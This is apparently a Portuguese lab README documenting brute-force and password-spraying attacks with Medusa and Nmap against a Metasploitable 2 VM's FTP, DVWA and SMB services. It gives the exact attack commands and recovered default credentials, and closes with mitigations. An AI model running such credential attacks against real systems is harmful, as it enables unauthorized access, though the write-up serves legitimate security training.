# 🛡️ Laboratório Prático: Ataque de Força Bruta com Medusa e Kali Linux

![Kali Linux](https://img.shields.io/badge/Kali_Linux-557C94?style=for-the-badge&logo=kali-linux&logoColor=white)
![Medusa](https://img.shields.io/badge/Tool-Medusa-red?style=for-the-badge)
![Nmap](https://img.shields.io/badge/Scanner-Nmap-blue?style=for-the-badge)
![VirtualBox](https://img.shields.io/badge/Lab-VirtualBox-183A61?style=for-the-badge&logo=virtualbox&logoColor=white)
![Security](https://img.shields.io/badge/Purpose-Educational-green?style=for-the-badge)

> **⚠️ AVISO ÉTICO E LEGAL:** Todo o conteúdo, comandos e testes documentados neste repositório foram executados exclusivamente em **ambiente de laboratório local, isolado e controlado** (VirtualBox - rede *Host-Only*), com fins estritamente educacionais para o desafio prático da DIO. Não execute testes de intrusão ou força bruta em sistemas sem autorização explícita e por escrito.

---

## 🎯 Objetivo do Projeto

Simular, documentar e analisar de forma didática ataques de força bruta e *password spraying* contra serviços intencionalmente vulneráveis (**FTP**, **HTTP/DVWA** e **SMB**) utilizando **Kali Linux** e **Medusa**, além de propor medidas práticas de mitigação e endurecimento (*hardening*).

---

## 🏗️ Arquitetura do Laboratório

O ambiente foi montado no **VirtualBox** utilizando uma rede **Host-Only** (`192.168.56.0/24`), garantindo isolamento total da internet:

```mermaid
flowchart LR
    A[Kali Linux - Atacante<br/>IP: 192.168.56.101] -->|Rede Host-Only isolada<br/>192.168.56.0/24| B[Metasploitable 2 - Alvo<br/>IP: 192.168.56.102]
    B --> C[Porta 21 - FTP]
    B --> D[Porta 80 - HTTP / DVWA]
    B --> E[Portas 139/445 - SMB] 
```
---

## 🔍 Passo 1: Reconhecimento e Mapeamento (Nmap)

Antes de qualquer tentativa de autenticação, foi realizada a descoberta do host e enumeração de serviços ativos:

    # Varredura detalhada de serviços e versões no alvo
    nmap -sV -sC -p 21,80,139,445 192.168.56.102

* **Porta 21/tcp:** `vsftpd 2.3.4` (Serviço FTP)
* **Porta 80/tcp:** Apache httpd 2.2.8 (Servidor Web executando DVWA)
* **Portas 139 e 445/tcp:** Samba smbd (Compartilhamentos de arquivo Windows/SMB)

---

## ⚔️ Passo 2: Execução do Ataque com Medusa

### A) Força Bruta em FTP (Porta 21)
O Medusa foi configurado para ler a lista de usuários e senhas locais e realizar tentativas simultâneas:

    medusa -h 192.168.56.102 -U wordlists/usuarios.txt -P wordlists/senhas.txt -M ftp -t 4

* **Resultado:** Credencial encontrada: `msfadmin` / `msfadmin`
* **Validação:** Conexão bem-sucedida via cliente interativo `ftp 192.168.56.102`.

---

### B) Ataque Web em Formulário HTTP (DVWA - Nível Low)
Simulação contra o módulo de login do Damn Vulnerable Web Application (DVWA):

    medusa -h 192.168.56.102 -u admin -P wordlists/senhas.txt -M http -m DIR:/dvwa/vulnerabilities/brute/ -m GET -m DENY-SIGNAL:"Username and/or password incorrect."

* **Resultado:** Credencial encontrada: `admin` / `password`.

---

### C) Password Spraying e Enumeração SMB (Portas 139/445)
Testando uma única senha provável (`msfadmin`) contra múltiplos possíveis usuários do sistema:

    medusa -h 192.168.56.102 -U wordlists/usuarios.txt -p msfadmin -M smbnt -t 4

* **Validação:** Listagem de compartilhamentos via `smbclient`:

    smbclient -L //192.168.56.102 -U msfadmin%msfadmin

---

## 🛡️ Medidas de Mitigação e Defesa (Tríade CID)

Para proteger os serviços em produção contra ataques automatizados de força bruta:

1. **Autenticação Multi-Fator (MFA):** Torna senhas fracas insuficientes para comprometer o acesso.
2. **Política de Bloqueio de Conta (Account Lockout) & Rate Limiting:** Bloqueio temporário após 3 a 5 tentativas malsucedidas.
3. **Fail2ban / IPS:** Bloqueio automático de endereços IP anômalos no firewall após falhas de autenticação repetidas.
4. **Endurecimento (Hardening):** Desativação de login root direto, exigência de chaves SSH/certificados em vez de senhas e desativação de SMBv1/acessos anônimos.

---

## 📖 Referências

* [Kali Linux Documentation](https://www.kali.org/docs/)
* [Medusa Parallel Network Login Auditor](https://github.com/jmk-foofus/medusa)
* [Nmap Reference Guide](https://nmap.org/book/man.html)
* [DVWA GitHub](https://github.com/digininja/DVWA)

---
**Autor:** @carlosroque-sec


